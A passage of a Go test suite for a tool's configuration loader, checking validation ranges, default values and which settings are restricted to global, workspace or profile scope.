		{
			name: "Should reject a depth above the storage limit", cfg: SessionMessagingConfig{MaxHops: 65},
			wantErr: "session.messaging.max_hops must be 0 (default) or between 1 and 64: 65",
		},
		{name: "Should accept a disabled rate budget", cfg: SessionMessagingConfig{RateLimitMessages: -1}},
		{name: "Should accept a custom reply watch TTL", cfg: SessionMessagingConfig{ReplyWatchTTL: time.Hour}},
		{
			name: "Should reject a reply watch TTL below one minute", cfg: SessionMessagingConfig{ReplyWatchTTL: time.Second},
			wantErr: "session.messaging.reply_watch_ttl must be 0 (never expire) or between 1m0s and 720h0m0s: 1s",
		},
		{
			name: "Should reject a negative budget other than -1", cfg: SessionMessagingConfig{RateLimitMessages: -2},
			wantErr: "session.messaging.rate_limit_messages must be -1 (disabled) or between 1 and 10000: -2",
		},
		{
			name:    "Should reject a promotion threshold below ten seconds",
			cfg:     SessionMessagingConfig{QueuePromoteAfter: time.Second},
			wantErr: "session.messaging.queue_promote_after must be 0 or between 10s and 24h0m0s: 1s",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			err := tc.cfg.Validate()
			if tc.wantErr == "" {
				if err != nil {
					t.Fatalf("Validate() error = %v, want nil", err)
				}
				return
			}
			if err == nil || err.Error() != tc.wantErr {
				t.Fatalf("Validate() error = %v, want %q", err, tc.wantErr)
			}
		})
	}
}

func TestLoadSessionComponentCatalog(t *testing.T) {
	for _, tc := range []struct {
		name string
		body string
		want bool
	}{
		{"Should enable the startup component catalog by default [UT-019]", "", true},
		{"Should honor an explicit false component catalog overlay [UT-019]", "[session]\ncomponent_catalog = false\n", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			home := t.TempDir()
			t.Setenv("COMPOZY_HOME", home)
			writeFile(t, filepath.Join(home, ConfigName), tc.body)

			cfg, err := Load()
			if err != nil {
				t.Fatal(err)
			}
			if got := cfg.Session.ComponentCatalog; got != tc.want {
				t.Fatalf("Session.ComponentCatalog = %v, want %v", got, tc.want)
			}
		})
	}
}

func TestLoadSessionDeriveConfig(t *testing.T) {
	load := func(t *testing.T, workspaceTOML string) (Config, error) {
		t.Helper()
		workspaceRoot := t.TempDir()
		t.Setenv("COMPOZY_HOME", filepath.Join(t.TempDir(), "home"))
		homePaths, err := ResolveHomePaths()
		if err != nil {
			t.Fatalf("ResolveHomePaths() error = %v", err)
		}
		if err := EnsureHomeLayout(homePaths); err != nil {
			t.Fatalf("EnsureHomeLayout() error = %v", err)
		}
		writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), workspaceTOML)
		return Load(WithWorkspaceRoot(workspaceRoot))
	}

	t.Run("Should apply the workspace overlay for session.derive", func(t *testing.T) {
		cfg, err := load(t, "[session.derive]\nmax_replay_bytes = 8192\nmax_message_bytes = 2048\n")
		if err != nil {
			t.Fatalf("Load() error = %v", err)
		}
		if cfg.Session.Derive.MaxReplayBytes != 8192 || cfg.Session.Derive.MaxMessageBytes != 2048 {
			t.Fatalf("Load() Session.Derive = %#v, want 8192/2048", cfg.Session.Derive)
		}
	})

	t.Run("Should reject a replay budget below the minimum at load", func(t *testing.T) {
		_, err := load(t, "[session.derive]\nmax_replay_bytes = 4095\n")
		if err == nil || !strings.Contains(err.Error(), "session.derive.max_replay_bytes must be at least 4096") {
			t.Fatalf("Load() error = %v, want max_replay_bytes validation", err)
		}
	})
}

// Invariant: session.spawn.max_children defaults to 5, rejects caps below 1, and loads from
// the global config. Owner: config loader; canonical config suite.
func TestSessionSpawnConfig(t *testing.T) {
	t.Run("Should default and validate the per-session child cap", func(t *testing.T) {
		cfg := DefaultWithHome(HomePaths{}).Session.Spawn
		if cfg.MaxChildren != 5 {
			t.Fatalf("default Session.Spawn = %#v, want max_children 5", cfg)
		}
		if err := cfg.Validate(); err != nil {
			t.Fatalf("default Session.Spawn.Validate() error = %v", err)
		}
		if err := (SessionSpawnConfig{MaxChildren: 1}).Validate(); err != nil {
			t.Fatalf("Validate(max_children 1) error = %v, want nil", err)
		}
		err := SessionSpawnConfig{MaxChildren: 0}.Validate()
		if err == nil || err.Error() != "session.spawn.max_children must be at least 1" {
			t.Fatalf("Validate(max_children 0) error = %v, want the minimum rule", err)
		}
	})

	load := func(t *testing.T, globalTOML string) (Config, error) {
		t.Helper()
		t.Setenv("COMPOZY_HOME", filepath.Join(t.TempDir(), "home"))
		homePaths, err := ResolveHomePaths()
		if err != nil {
			t.Fatalf("ResolveHomePaths() error = %v", err)
		}
		if err := EnsureHomeLayout(homePaths); err != nil {
			t.Fatalf("EnsureHomeLayout() error = %v", err)
		}
		writeFile(t, homePaths.ConfigFile, globalTOML)
		return Load()
	}

	t.Run("Should load the configured cap from the global config", func(t *testing.T) {
		cfg, err := load(t, "[session.spawn]\nmax_children = 10\n")
		if err != nil {
			t.Fatalf("Load() error = %v", err)
		}
		if cfg.Session.Spawn.MaxChildren != 10 {
			t.Fatalf("Load() Session.Spawn = %#v, want max_children 10", cfg.Session.Spawn)
		}
	})

	t.Run("Should reject a cap below the minimum at load", func(t *testing.T) {
		_, err := load(t, "[session.spawn]\nmax_children = 0\n")
		if err == nil || !strings.Contains(err.Error(), "session.spawn.max_children must be at least 1") {
			t.Fatalf("Load() error = %v, want max_children validation", err)
		}
	})

	t.Run("Should keep the cap global-only", func(t *testing.T) {
		_, err := loadWorkspaceConfigOverlayBytes([]byte("[session.spawn]\nmax_children = 10\n"), "workspace.toml")
		if err == nil || !strings.Contains(err.Error(), "session.spawn settings are global-only") {
			t.Fatalf("workspace overlay error = %v, want global-only rejection", err)
		}
		path := []string{"session", "spawn", "max_children"}
		if err := ValidateConfigWriteScope(WriteScopeUser, path); err != nil {
			t.Fatalf("ValidateConfigWriteScope(user) error = %v, want nil", err)
		}
		if err := ValidateConfigWriteScope(WriteScopeWorkspace, path); err == nil ||
			!strings.Contains(err.Error(), "global-only") {
			t.Fatalf("ValidateConfigWriteScope(workspace) error = %v, want global-only denial", err)
		}
		policy, err := ClassifyToolConfigPath(path)
		if err != nil || policy.Denial != ConfigPathAllowed || policy.Kind != ConfigValueInt {
			t.Fatalf("ClassifyToolConfigPath() = %#v, %v; want a writable int key", policy, err)
		}
		mutationErr, ok := errors.AsType[ValidationError](validateProfileMutationPath(path))
		if !ok || mutationErr.Code != profileConfigKeyDeniedCode {
			t.Fatalf("validateProfileMutationPath() error = %#v, want profile denial", mutationErr)
		}
		for _, profileTOML := range []string{
			"[session.spawn]\nmax_children = 10\n",
			"session = { spawn = { max_children = 10 } }\n",
		} {
			cfg := DefaultWithHome(HomePaths{})
			profileFile := filepath.Join(t.TempDir(), "profile.toml")
			writeFile(t, profileFile, profileTOML)
			err = applyProfileConfigOverlayFile(profileFile, &cfg, "test-profile")
			overlayErr, ok := errors.AsType[ValidationError](err)
			if !ok || overlayErr.Code != profileConfigKeyDeniedCode || overlayErr.Path != "session.spawn" {
				t.Fatalf("profile overlay %q error = %#v, want session.spawn denial", profileTOML, err)
			}
			if cfg.Session.Spawn.MaxChildren != DefaultSessionSpawnMaxChildren {
				t.Fatalf("Session.Spawn after denied profile overlay %q = %#v, want the default",
					profileTOML, cfg.Session.Spawn)
			}
		}
	})
}

// Invariant: released config files retain their content while restart defaults are added in memory;
// explicit false and zero overrides survive decoding. Owner: config loader; canonical config suite.
func TestLoadSessionRestartConfig(t *testing.T) {
	t.Run("Should preserve old user config and apply explicit restart opt-out", func(t *testing.T) {
		home := filepath.Join(t.TempDir(), "home")
		t.Setenv("COMPOZY_HOME", home)
		homePaths, err := ResolveHomePaths()
		if err != nil {
			t.Fatal(err)
		}
		if err := EnsureHomeLayout(homePaths); err != nil {
			t.Fatal(err)
		}
		old := "[session.stop]\ncooperative_grace = '7s'\n"
		writeFile(t, homePaths.ConfigFile, old)
		cfg, err := Load()
		if err != nil {
			t.Fatal(err)
		}
		if !cfg.Session.Restart.AutoContinue || cfg.Session.Restart.MaxAttempts != 3 ||
			cfg.Session.Restart.Window != 5*time.Minute || cfg.Session.Stop.CooperativeGrace != 7*time.Second {
			t.Fatalf("old config defaults = %#v", cfg.Session)
		}
		retained, err := os.ReadFile(homePaths.ConfigFile)
		if err != nil || string(retained) != old {
			t.Fatalf("old config changed: %q, %v", retained, err)
		}
		writeFile(
			t,
			homePaths.ConfigFile,
			old+"\n[session.restart]\nauto_continue = false\nmax_attempts = 2\nwindow = '1m'\n[daemon]\nshutdown_grace = '0s'\n",
		)
		cfg, err = Load()
		if err != nil {
			t.Fatal(err)
		}
		if cfg.Session.Restart.AutoContinue || cfg.Session.Restart.MaxAttempts != 2 ||
			cfg.Session.Restart.Window != time.Minute || cfg.Daemon.ShutdownGrace != 0 {
			t.Fatalf("explicit restart override = %#v, grace=%s", cfg.Session.Restart, cfg.Daemon.ShutdownGrace)
		}
	})
}

// Invariant: quiet, grace, and idle release are independent nonnegative durations.
// Owner: config decoder/validator; canonical config suite.
func TestSessionSupervisionConfigValidateQuietAndGrace(t *testing.T) {
	t.Parallel()

	t.Run("Should default idle release to 30 minutes", func(t *testing.T) {
		t.Parallel()
		if got := DefaultSessionSupervisionConfig().IdleReleaseAfter; got != 30*time.Minute {
			t.Fatalf("default idle_release_after = %s, want 30m", got)
		}
	})

	for _, value := range []time.Duration{0, time.Second, 2 * time.Minute} {
		t.Run("Should accept grace and idle release of "+value.String(), func(t *testing.T) {
			t.Parallel()
			cfg := DefaultSessionSupervisionConfig()
			cfg.QuietAfter, cfg.StopGrace, cfg.IdleReleaseAfter = 2*time.Minute, value, value
			if err := cfg.Validate(); err != nil {
				t.Fatalf("Validate(stop_grace=idle_release_after=%s) error = %v", value, err)
			}
		})
	}

	for _, field := range []string{"quiet_after", "stop_grace", "idle_release_after"} {
		t.Run("Should reject a negative "+field, func(t *testing.T) {
			t.Parallel()
			cfg := DefaultSessionSupervisionConfig()
			switch field {
			case "quiet_after":
				cfg.QuietAfter = -time.Second
			case "stop_grace":
				cfg.StopGrace = -time.Second
			default:
				cfg.IdleReleaseAfter = -time.Second
			}
			if err := cfg.Validate(); err == nil || !strings.Contains(err.Error(), field) {
				t.Fatalf("Validate() error = %v, want %s validation", err, field)
			}
		})
	}
}

func TestSessionSupervisionConfigValidateRejectsNegativePromptDeadline(t *testing.T) {
	t.Run("Should reject negative prompt deadline", func(t *testing.T) {
		t.Parallel()

		cfg := DefaultSessionSupervisionConfig()
		cfg.PromptDeadline = -time.Second

		err := cfg.Validate()
		if err == nil {
			t.Fatal("SessionSupervisionConfig.Validate() error = nil, want non-nil")
		}
		if !strings.Contains(err.Error(), "session.supervision.prompt_deadline") {
			t.Fatalf("SessionSupervisionConfig.Validate() error = %v, want prompt deadline context", err)
		}
	})
}

func TestObservabilityConfigValidateRetentionDays(t *testing.T) {
	t.Run("Should allow zero as keep history", func(t *testing.T) {
		t.Parallel()

		cfg := validObservabilityConfigForTest()
		cfg.RetentionDays = 0

		if err := cfg.Validate(); err != nil {
			t.Fatalf("ObservabilityConfig.Validate() error = %v, want nil for keep-history retention", err)
		}
	})

	t.Run("Should reject negative retention days", func(t *testing.T) {
		t.Parallel()

		cfg := validObservabilityConfigForTest()
		cfg.RetentionDays = -1

		err := cfg.Validate()
		if err == nil {
			t.Fatal("ObservabilityConfig.Validate() error = nil, want non-nil")
		}
		if !strings.Contains(err.Error(), "observability.retention_days must be zero or positive") {
			t.Fatalf("ObservabilityConfig.Validate() error = %v, want retention_days context", err)
		}
	})

	t.Run("Should reject negative agent probe timeout", func(t *testing.T) {
		t.Parallel()

		cfg := validObservabilityConfigForTest()
		cfg.AgentProbeTimeout = -time.Second

		err := cfg.Validate()
		if err == nil {
			t.Fatal("ObservabilityConfig.Validate() error = nil, want non-nil")
		}
		if !strings.Contains(err.Error(), "observability.agent_probe_timeout must be zero or positive") {
			t.Fatalf("ObservabilityConfig.Validate() error = %v, want agent_probe_timeout context", err)
		}
	})
}

func validObservabilityConfigForTest() ObservabilityConfig {
	return ObservabilityConfig{
		Enabled:        true,
		MaxGlobalBytes: 1,
		Transcripts: ObservabilityTranscriptConfig{
			Enabled:            true,
			SegmentBytes:       1,
			MaxBytesPerSession: 1,
		},
	}
}

func TestLoadWorkspaceAddsValuesWithoutClobberingGlobal(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[observability]
enabled = true
retention_days = 7
max_global_bytes = 1000

[observability.transcripts]
enabled = true
segment_bytes = 128
max_bytes_per_session = 2048

[providers.claude]
auth_mode = "bound_secret"
[providers.claude.models]
default = "global-model"
`)
	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[observability.transcripts]
segment_bytes = 256

	[providers.claude]
	auth_mode = "bound_secret"
	[[providers.claude.credential_slots]]
	name = "api_key"
	target_env = "WORKSPACE_KEY"
	secret_ref = "env:WORKSPACE_KEY"
	kind = "api_key"
	required = true
	`)

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}

	if cfg.Observability.Enabled != true || cfg.Observability.RetentionDays != 7 ||
		cfg.Observability.MaxGlobalBytes != 1000 {
		t.Fatalf("Load() Observability = %#v", cfg.Observability)
	}
	if cfg.Observability.Transcripts.SegmentBytes != 256 || cfg.Observability.Transcripts.MaxBytesPerSession != 2048 {
		t.Fatalf("Load() Transcripts = %#v", cfg.Observability.Transcripts)
	}

	claude, err := cfg.ResolveProvider("claude")
	if err != nil {
		t.Fatalf("ResolveProvider() error = %v", err)
	}
	if claude.Models.Default != "global-model" {
		t.Fatalf("ResolveProvider() = %#v", claude)
	}
	if slots := claude.EffectiveCredentialSlots(); len(slots) != 1 ||
		slots[0].TargetEnv != "WORKSPACE_KEY" ||
		slots[0].SecretRef != "env:WORKSPACE_KEY" {
		t.Fatalf("ResolveProvider() CredentialSlots = %#v, want WORKSPACE_KEY slot", slots)
	}
}

func TestLoadWithoutWorkspaceRootIgnoresCurrentDirectoryWorkspaceFiles(t *testing.T) {
	// Intentionally not parallel: this test mutates process-global cwd via os.Chdir.
	homeRoot := filepath.Join(t.TempDir(), "home")
	dotenvHome := filepath.Join(t.TempDir(), "dotenv-home")
	cwd := t.TempDir()

	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}
	writeFile(t, homePaths.ConfigFile, `
[http]
port = 3030
`)

	dotenvPaths, err := ResolveHomePathsFrom(dotenvHome)
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}
	if err := EnsureHomeLayout(dotenvPaths); err != nil {
		t.Fatalf("EnsureHomeLayout(dotenv) error = %v", err)
	}
	writeFile(t, dotenvPaths.ConfigFile, `
[http]
port = 9090
`)

	writeFile(t, filepath.Join(cwd, ".env"), "COMPOZY_HOME="+dotenvHome+"\n")
	writeFile(t, filepath.Join(cwd, DirName, ConfigName), `
[http]
port = 4242
`)

	previousWD, err := os.Getwd()
	if err != nil {
		t.Fatalf("Getwd() error = %v", err)
	}
	if err := os.Chdir(cwd); err != nil {
		t.Fatalf("Chdir(%q) error = %v", cwd, err)
	}
	t.Cleanup(func() {
		if err := os.Chdir(previousWD); err != nil {
			t.Fatalf("restore working directory: %v", err)
		}
	})

	cfg, err := Load()
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}

	if got, want := cfg.HTTP.Port, 3030; got != want {
		t.Fatalf("Load() HTTP.Port = %d, want %d", got, want)
	}
	if got, want := cfg.Daemon.Socket, homePaths.DaemonSocket; got != want {
		t.Fatalf("Load() Daemon.Socket = %q, want %q", got, want)
	}
}

func TestLoadWithWorkspaceRootUsesExplicitRootOnly(t *testing.T) {
	workspaceRoot := t.TempDir()
	otherWorkspace := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")

	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}
	writeFile(t, homePaths.ConfigFile, `
[http]
host = "localhost"
port = 2123
`)
	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[http]
port = 4242
`)
	writeFile(t, filepath.Join(otherWorkspace, DirName, ConfigName), `
[http]
port = 9999
`)

	previousWD, err := os.Getwd()
	if err != nil {
		t.Fatalf("Getwd() error = %v", err)
	}
	if err := os.Chdir(otherWorkspace); err != nil {
		t.Fatalf("Chdir(%q) error = %v", otherWorkspace, err)
	}
	t.Cleanup(func() {
		if err := os.Chdir(previousWD); err != nil {
			t.Fatalf("restore working directory: %v", err)
		}
	})

	cfg, err := Load(WithWorkspaceRoot(workspaceRoot))
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}

	if got, want := cfg.HTTP.Port, 4242; got != want {
		t.Fatalf("Load() HTTP.Port = %d, want %d", got, want)
	}

	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[marketplace.catalog]
ttl = "30m"
`)
	_, err = Load(WithWorkspaceRoot(workspaceRoot))
	if err == nil || !strings.Contains(err.Error(), "marketplace catalog settings are global-only") {
		t.Fatalf("Load(workspace Marketplace config) error = %v, want global-only rejection", err)
	}

	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[shell.sessions]
sort = "attention"
`)
	_, err = Load(WithWorkspaceRoot(workspaceRoot))
	if err == nil || !strings.Contains(err.Error(), "shell settings are global-only") {
		t.Fatalf("Load(workspace shell config) error = %v, want global-only rejection", err)
	}

	writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), `
[desktop]
editor_command = "x {path}"
`)
	_, err = Load(WithWorkspaceRoot(workspaceRoot))
	if err == nil || !strings.Contains(err.Error(), "desktop settings are global-only") {
		t.Fatalf("Load(workspace desktop config) error = %v, want global-only rejection", err)
	}

	for _, tc := range []struct{ name, contents string }{
		{name: "Should reject a workspace mcp.stdio idle timeout", contents: "[mcp.stdio]\nidle_timeout = \"1m\"\n"},
		{name: "Should reject a workspace mcp status probe timeout", contents: "[mcp]\nstatus_probe_timeout = \"1m\"\n"},
		{name: "Should reject a workspace mcp tool call timeout", contents: "[mcp]\ntool_call_timeout = \"1m\"\n"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			writeFile(t, filepath.Join(workspaceRoot, DirName, ConfigName), tc.contents)
			_, err := Load(WithWorkspaceRoot(workspaceRoot))
			if err == nil || !strings.Contains(err.Error(), "mcp.stdio settings are global-only") {
				t.Fatalf("Load(workspace %q) error = %v, want global-only rejection", tc.contents, err)
			}
		})
	}
}

func TestDesktopSettingsAreMachineOnly(t *testing.T) {
	t.Parallel()
	const path = "desktop.editor_command"
	t.Run("Should deny the desktop editor command in profile overlays", func(t *testing.T) {
		t.Parallel()
		_, err := loadProfileConfigOverlayBytes([]byte("[desktop]\neditor_command = \"x {path}\"\n"), "profile.toml")
		validationErr, ok := errors.AsType[ValidationError](err)
		if !ok || validationErr.Code != profileConfigKeyDeniedCode || validationErr.Path != "desktop" {
			t.Fatalf("profile overlay error = %#v, want machine-only denial for the desktop table", err)
		}
	})
	t.Run("Should restrict desktop editor command writes to user scope", func(t *testing.T) {
		t.Parallel()
		parts := strings.Split(path, ".")
		if err := ValidateConfigWriteScope(WriteScopeUser, parts); err != nil {
			t.Fatalf("user write error = %v", err)
		}
		if err := ValidateConfigWriteScope(WriteScopeWorkspace, parts); err == nil ||
			!strings.Contains(err.Error(), "global-only") {
			t.Fatalf("workspace write error = %v, want global-only denial", err)
		}
		err := ValidateConfigWriteScope(WriteScopeProfile, parts)
		validationErr, ok := errors.AsType[ValidationError](err)
		if !ok || validationErr.Code != profileConfigKeyDeniedCode || validationErr.Path != path {
			t.Fatalf("profile write error = %#v, want machine-only denial", err)
		}
	})
}

func TestLoadForHomeSkipsDuplicateWorkspaceOverlay(t *testing.T) {
	t.Parallel()

	t.Run("Should apply the global config once when the workspace root contains Compozy home", func(t *testing.T) {
		t.Parallel()

		operatorHome := t.TempDir()
		homePaths, err := ResolveHomePathsFrom(filepath.Join(operatorHome, DirName))
		if err != nil {
			t.Fatalf("ResolveHomePathsFrom() error = %v", err)
		}
		if err := EnsureHomeLayout(homePaths); err != nil {
			t.Fatalf("EnsureHomeLayout() error = %v", err)
		}
		writeFile(t, homePaths.ConfigFile, "[http]\nport = 4242\n")

		cfg, err := LoadForHome(homePaths, WithWorkspaceRoot(operatorHome))
		if err != nil {
			t.Fatalf("LoadForHome() error = %v", err)
		}
		if got, want := cfg.HTTP.Port, 4242; got != want {
			t.Fatalf("LoadForHome() HTTP.Port = %d, want %d", got, want)
		}
	})
}

func TestLoadRejectsUnknownConfigKeys(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[http]
port = 2123
unknown = true
`)

	if _, err := Load(WithWorkspaceRoot(workspaceRoot)); err == nil {
		t.Fatal("Load() error = nil, want non-nil")
	}
}

func TestLoadRejectsRemovedExtensionMarketplaceConfig(t *testing.T) {
	t.Run("Should reject the removed extension marketplace configuration", func(t *testing.T) {
		t.Parallel()

		_, err := loadConfigOverlayBytes([]byte(`[extensions.marketplace]
allow_unverified = true
`), "legacy-extension-config.toml")
		if err == nil {
			t.Fatal("loadConfigOverlayBytes() error = nil, want removed-key rejection")
		}
		for _, fragment := range []string{
			"extensions.marketplace.allow_unverified",
			"extensions.trust.allow_unverified",
		} {
			if !strings.Contains(err.Error(), fragment) {
				t.Fatalf("loadConfigOverlayBytes() error = %v, want fragment %q", err, fragment)
			}
		}
	})
}

func TestLoadRejectsTimeoutOnSessionBackedRoles(t *testing.T) {
	t.Parallel()

	t.Run("Should reject timeout on "+string(RoleAutoTitle), func(t *testing.T) {
		t.Parallel()

		contents := []byte("[roles." + string(RoleAutoTitle) + "]\ntimeout = \"1s\"\n")
		_, err := loadConfigOverlayBytes(contents, "roles.toml")
		if err == nil {
			t.Fatal("loadConfigOverlayBytes() error = nil, want unknown-key rejection")
		}
		path := "roles." + string(RoleAutoTitle) + ".timeout"
		if !strings.Contains(err.Error(), path) {
			t.Fatalf("loadConfigOverlayBytes() error = %v, want %s", err, path)
		}
	})

	t.Run("Should ignore retired coordinator role keys", func(t *testing.T) {
		t.Parallel()

		contents := []byte("[roles.coordinator]\ntimeout = \"1s\"\n")
		if _, err := loadConfigOverlayBytes(contents, "roles.toml"); err != nil {
			t.Fatalf("loadConfigOverlayBytes() error = %v, want retired coordinator key ignored", err)
		}
	})
}

func TestLoadRejectsRemovedConfigKeys(t *testing.T) {
	t.Parallel()

	t.Run("Should ignore the retired autonomy coordinator table", func(t *testing.T) {
		t.Parallel()

		if _, err := loadConfigOverlayBytes(
			[]byte("[autonomy.coordinator]\nenabled = true\n"),
			"removed-role-key.toml",
		); err != nil {
			t.Fatalf("loadConfigOverlayBytes() error = %v, want retired autonomy table ignored", err)
		}
	})

	t.Run("Should reject the session auto title flag", func(t *testing.T) {
		t.Parallel()

		_, err := loadConfigOverlayBytes(
			[]byte("[session]\nauto_title_enabled = false\n"),
			"removed-role-key.toml",
		)
		if err == nil || !strings.Contains(err.Error(), "session.auto_title_enabled") {
			t.Fatalf("loadConfigOverlayBytes() error = %v, want removed key session.auto_title_enabled", err)
		}
	})
}

func TestLoadRejectsUnknownSkillsConfigKeys(t *testing.T) {
	workspaceRoot := t.TempDir()
	homeRoot := filepath.Join(t.TempDir(), "home")
	t.Setenv("COMPOZY_HOME", homeRoot)

	homePaths, err := ResolveHomePaths()
	if err != nil {
		t.Fatalf("ResolveHomePaths() error = %v", err)
	}
	if err := EnsureHomeLayout(homePaths); err != nil {
		t.Fatalf("EnsureHomeLayout() error = %v", err)
	}

	writeFile(t, homePaths.ConfigFile, `
[skills]
poll_interval = "3s"
unknown = true
`)

	_, err = Load(WithWorkspaceRoot(workspaceRoot))
	if err == nil {
		t.Fatal("Load() error = nil, want non-nil")
	}
	if !strings.Contains(err.Error(), "skills.unknown") {
		t.Fatalf("Load() error = %v, want skills.unknown in message", err)
	}
}

func TestDefaultWithHomeSetsExtensionConfigDefaults(t *testing.T) {
	homePaths, err := ResolveHomePathsFrom(filepath.Join(t.TempDir(), "home"))
	if err != nil {
		t.Fatalf("ResolveHomePathsFrom() error = %v", err)
	}

	cfg := DefaultWithHome(homePaths)
	if cfg.Skills.AllowedMarketplaceHooks != nil {
		t.Fatalf(
			"DefaultWithHome() Skills.AllowedMarketplaceHooks = %#v, want nil/empty",
			cfg.Skills.AllowedMarketplaceHooks,
		)
	}

	if !cfg.Extensions.Trust.AllowUnverified {
		t.Fatal("DefaultWithHome() Extensions.Trust.AllowUnverified = false, want true")
	}
	if !cfg.Extensions.Sources.GitHub.Enabled || cfg.Extensions.Sources.GitHub.BaseURL != "https://api.github.com" {
		t.Fatalf("DefaultWithHome() Extensions.Sources.GitHub = %#v", cfg.Extensions.Sources.GitHub)
	}
	if !cfg.Extensions.Sources.Git.Enabled {
		t.Fatal("DefaultWithHome() Extensions.Sources.Git.Enabled = false, want true")
	}
	if cfg.Extensions.Dev.WatchInterval != 2*time.Second {
		t.Fatalf("DefaultWithHome() Extensions.Dev.WatchInterval = %s, want 2s", cfg.Extensions.Dev.WatchInterval)
	}
	if len(cfg.Extensions.Resources.AllowedKinds) != 0 ||
		cfg.Extensions.Resources.MaxScope != "" ||
		cfg.Extensions.Resources.SnapshotRateLimit != (ExtensionsResourceRateLimitConfig{}) ||
		cfg.Extensions.Resources.OperatorWriteRateLimit != (ExtensionsResourceRateLimitConfig{}) {
		t.Fatalf("DefaultWithHome() Extensions.Resources = %#v, want zero value", cfg.Extensions.Resources)
	}
}

func TestExtensionsConfigValidateSourcesAndDevelopment(t *testing.T) {
	tests := []struct {
		name        string
		cfg         ExtensionsConfig
		wantErrPath string
	}{
		{
			name: "ShouldAcceptValidSourceAndDevelopmentConfig",
			cfg: ExtensionsConfig{
				Sources: ExtensionsSourcesConfig{
					GitHub: ExtensionsGitHubSourceConfig{Enabled: true, BaseURL: "https://api.github.example.test"},
				},
				Dev: ExtensionsDevConfig{WatchInterval: time.Second},
			},
		},
		{
			name: "ShouldAcceptEmptyConfig",
			cfg:  ExtensionsConfig{},
		},
		{
			name: "ShouldRejectGitHubBaseURLWithoutHost",
			cfg: ExtensionsConfig{
				Sources: ExtensionsSourcesConfig{
					GitHub: ExtensionsGitHubSourceConfig{Enabled: true, BaseURL: "https://"},
				},
			},
			wantErrPath: "extensions.sources.github.base_url",
		},
		{
			name: "ShouldRejectNonPositiveWatchInterval",
			cfg: ExtensionsConfig{
				Dev: ExtensionsDevConfig{WatchInterval: -time.Second},
			},
			wantErrPath: "extensions.dev.watch_interval",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := tt.cfg.Validate()
			if tt.wantErrPath == "" {
				if err != nil {
					t.Fatalf("ExtensionsConfig.Validate() error = %v", err)
				}
				return
			}
			if err == nil {
				t.Fatal("ExtensionsConfig.Validate() error = nil, want extension config validation failure")
			}
			if !strings.Contains(err.Error(), tt.wantErrPath) {
				t.Fatalf("ExtensionsConfig.Validate() error = %v, want %s context", err, tt.wantErrPath)
			}
		})
	}

	t.Run("ShouldWarnForHTTPBaseURL", func(t *testing.T) {
		// This subtest swaps slog.Default(), so the parent test must remain
		// non-parallel to avoid cross-test interference.
		var logs bytes.Buffer
		original := slog.Default()
		slog.SetDefault(slog.New(slog.NewTextHandler(&logs, &slog.HandlerOptions{Level: slog.LevelWarn})))
		defer slog.SetDefault(original)

		cfg := ExtensionsConfig{
			Sources: ExtensionsSourcesConfig{
				GitHub: ExtensionsGitHubSourceConfig{Enabled: true, BaseURL: "http://api.github.example.test"},
			},
		}

		if err := cfg.Validate(); err != nil {
			t.Fatalf("ExtensionsConfig.Validate(http) error = %v", err)
		}
		if !strings.Contains(logs.String(), "insecure http scheme") {
			t.Fatalf("ExtensionsConfig.Validate(http) logs = %q, want insecure http scheme warning", logs.String())
		}

		logs.Reset()
		cfg.Sources.GitHub.BaseURL = "http://127.0.0.1:2123"
		if err := cfg.Validate(); err != nil {
			t.Fatalf("ExtensionsConfig.Validate(loopback HTTP) error = %v", err)
		}
		if logs.Len() != 0 {
			t.Fatalf("ExtensionsConfig.Validate(loopback HTTP) logs = %q, want none", logs.String())
		}
	})
}

func TestExtensionsConfigValidateResourcesConfig(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name        string
		cfg         ExtensionsConfig
		wantErrPath string
	}{
		{
			name: "ShouldAcceptValidResourcePolicy",
			cfg: ExtensionsConfig{
				Resources: ExtensionsResourcesConfig{
					AllowedKinds: []resources.ResourceKind{
						resources.ResourceKind("tool"),
						resources.ResourceKind("mcp_server"),
					},
					MaxScope: resources.ResourceScopeKindWorkspace,
					SnapshotRateLimit: ExtensionsResourceRateLimitConfig{
						Requests: 2,
						Window:   5 * time.Second,
						Queue:    1,
					},
					OperatorWriteRateLimit: ExtensionsResourceRateLimitConfig{
						Requests: 10,
